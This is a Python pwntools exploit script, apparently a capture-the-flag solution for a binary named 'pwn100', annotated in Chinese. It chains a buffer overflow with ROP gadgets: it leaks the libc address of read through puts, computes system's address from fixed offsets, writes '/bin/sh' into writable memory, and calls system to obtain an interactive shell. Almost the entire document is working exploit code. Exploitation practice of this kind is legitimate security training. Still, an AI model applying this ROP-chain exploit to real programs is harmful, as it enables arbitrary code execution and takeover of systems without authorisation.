#!/usr/bin/python
#coding:utf-8

from pwn import *

elf1 = ELF('./pwn100')
elf=process('./pwn100')
puts_plt_addr=0x400500      #puts函数地址
read_got_addr=elf1.got['read'] #read在got表中的地址（动态）

start_addr=0x400550         #程序开始
read_libc_addr=0xEA7C0      #read在libc文件中的地址   本机0xEA7C0   F8880
system_libc_addr=0x44BF0    #system在libc文件中的地址  本机0x44BF0   456A0
gadget1_addr=0x40075A       #mov;...;call
gadget2_addr=0x400740       #pop;pop;pop...
gadget3_addr=0x400763       #pop rdi; retn

payload='A'*72              #padding
payload+=p64(gadget3_addr)  #pop rdi; retn
payload+=p64(read_got_addr) #puts的参数，read在内存中的地址
payload+=p64(puts_plt_addr) #retn直接返回的就是puts
payload+=p64(start_addr)    #回到开始状态重新来，还没有getshell
payload+='B'*(200-len(payload))  #补充到200

elf.send(payload)
elf.recvuntil('bye~\n')
read_addr=u64(elf.recv()[:-1].ljust(8, '\x00'))
system_addr=read_addr - read_libc_addr+system_libc_addr #公式

binsh_addr=0x601040         #选择的binsh存储位置
payload='A'*72              #padding
payload+=p64(gadget1_addr)  #gadget1
payload+=p64(0)             #rbx寄存器=0，方便之后直接call到r12,
payload+=p64(1)             #rbp = 1，阻止跳转
payload+=p64(read_got_addr)     #read的地址，call这里
payload+=p64(8)             #read函数第三个参数，一会gadget2会将它给rdx
payload+=p64(binsh_addr)    #read函数第二个参数，一会gadget2会将它给rsi
payload+=p64(0)             #read函数第一个参数，一会gadget2会将它给rdi
payload+=p64(gadget2_addr)  #gadget1最后的retn会将这里转给rip，也就是接下来执行gadget2
payload+='C'*56             #gadget2执行完后会自动再执行一遍gadget1，有1个降栈和6个出栈操作，共56字节
payload+=p64(start_addr)    #之后retn会将这里给rip，继续重新开始
payload+='B'*(200-len(payload))  #补充到200

elf.send(payload)
elf.recvuntil('bye~\n')
elf.send("/bin/sh\x00")


payload='A'*72              #padding
payload+=p64(gadget3_addr)  #pop rdi; retn
payload+=p64(binsh_addr)    #system的参数binsh
payload+=p64(system_addr)   #retn直接返回的就是system
payload+='B'*(200-len(payload))  #补充到200
elf.send(payload)

elf.interactive()
